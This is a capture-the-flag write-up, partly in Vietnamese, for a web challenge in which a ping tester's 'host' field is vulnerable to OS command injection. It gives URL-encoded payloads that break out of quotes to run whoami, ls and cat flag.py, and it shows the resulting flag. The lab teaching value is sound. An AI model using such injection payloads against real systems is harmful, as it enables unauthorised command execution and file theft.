---
title: Ping Playground
date: 2026-12-24
category: web
tags: [Command-injection, url-encoding]
description: Bingbingbing
thumbnail: Ping.png
---

## Challenge description
Christmas is coming! Santa's IT elves have set up a simple ping tester to check if the workshop's servers are reachable. Can you find a way to get the flag?

Flag format: UTECTF{...}
>Hint: OS Command Injection
## Analyzing
Đây là 1 đề black-box mà mình làm sau khi giải kết thúc.

Truy cập vào url đề cho, vào ```/ping```

![image](/images/Ping-Playground/ryMKGH9Zmx.png)


Trước tiên phải hiểu được lệnh ```ping```
- [ping](https://www.dienmayxanh.com/kinh-nghiem-hay/ping-la-gi-y-nghia-va-cach-kiem-tra-ping-don-gian-1470950?srsltid=AY6E96001F3aVj67IuYGkL4E8d5GcDHtE5xTYkNX2KP7JW2g5pzMNRm4) là gì?

>TL;DR: Lệnh gửi vài gói tin nhỏ đến IP đã đưa rồi đo xem có phản hồi không và mất bao lâu, để kiểm tra xem một máy tính khác có "sống" và kết nối mạng tới được không.

Dùng Burp suite để bắt gói tin này lại khi thử với Ip web gợi ý:

![image](/images/Ping-Playground/B1eBIB5-Xl.png)

Nhìn thấy được:

HTTP Method: ```POST``` 

```Content-Type``` của Response là ```application/x-www-form-urlencoded```

Tham số: ```host```


=> Có thể suy ra được payload sẽ cần phải encode sang url, có thể dùng công cụ có sẵn của ```Burp suite```.

Vậy cần phải nhập gì vào ```host``` ?

Sau đó mình thử ping với những ip hợp lệ.

Những Ip hợp lệ như

- Ip: ```8.8.8.8```
- Ip: ```127.0.0.1```

Đều cho ta kết quả tương tự nhau:
 
 ``` html
PING 8.8.8.8 (8.8.8.8): 56 data bytes
64 bytes from 8.8.8.8: seq=0 ttl=42 time=24.245 ms
64 bytes from 8.8.8.8: seq=1 ttl=42 time=24.206 ms
64 bytes from 8.8.8.8: seq=2 ttl=42 time=24.346 ms

--- 8.8.8.8 ping statistics ---
3 packets transmitted, 3 packets received, 0% packet loss
round-trip min/avg/max = 24.206/24.265/24.346 ms
```


Sau đó mình thử chèn thêm 1 Linux command đơn giản vào ```host``` bằng cách dùng ```shell metacharacters``` để tách Ip web nhận được và command ra
```
host=8.8.8.8%3bwhoami
```

- Ping Result trong response:
```htmle!
an error occurred while executing the command. -&gt; 
ping -c 3 &#34;8.8.8.8;whoami&#34;
```
Để dễ đọc hơn thì ta decoding dòng chứa command ```ping```, có thể dùng tools có sẵn trong burp suite:

![images](/images/Ping-Playground/rkNJ1UqZXl.png)

Ta được
```
ping -c 3 "8.8.8.8;whoami"
```

Có thể thấy những gì nhập vào host đều sẽ được đưa vào bên trong 2 dấu ```"``` có sẵn.

Vậy có thể kết luận rằng payload ta cần nhập phải:

- Phá được dấu ```"``` có sẵn.
- Tách Ip nhập vào và mã thực thi bằng ```Shell metacharacters```
- Sau khi nhập xong thì encode sang url.
### Solution
Đầu tiên là thử trước với 1 lệnh đơn giản:

```
host=8.8.8.8"%3b"whoami
```
khi này dòng lệnh ping trong response sẽ trông như thế này:

```
ping -c 3 "8.8.8.8";"whoami"
```
(decoded)

Web nhận được 1 Ip hợp lệ, và cũng thực hiện luôn command đi kèm.

![images](/images/Ping-Playground/HJ3l1O9ZXg.png)

dòng ```dreamhack``` ở dưới cùng đã cho thấy có thể thực thi mã để tìm ra flag.

Sau đó liệt kê ```ls```

```htmla!
<pre>
...
DirtyWrap.py
__pycache__
app.py
flag.py
requirements.txt
static
templates
</pre>
```

Cuối cùng ta dùng đọc luôn file ```flag.py```

Lưu ý: Cần thêm dấu " để khi chèn command vào thì lệnh ping sẽ trông như thế này:

![image](https://hackmd.io/_uploads/ByhIq25WXg.png)


```
host=8.8.8.8"%3bcat+flag.py"
```

Response:
```htmla!
<pre>
PING 8.8.8.8 (8.8.8.8): 56 data bytes
64 bytes from 8.8.8.8: seq=0 ttl=42 time=24.230 ms
64 bytes from 8.8.8.8: seq=1 ttl=42 time=24.256 ms
64 bytes from 8.8.8.8: seq=2 ttl=42 time=24.178 ms

--- 8.8.8.8 ping statistics ---
3 packets transmitted, 3 packets received, 0% packet loss
round-trip min/avg/max = 24.178/24.221/24.256 ms
FLAG = &#34;UTECTF{p1ng_c0mm4nd_1nj3ct10n_2026}&#34;
</pre>
```

### Flag
```UTECTF{p1ng_c0mm4nd_1nj3ct10n_2026}```
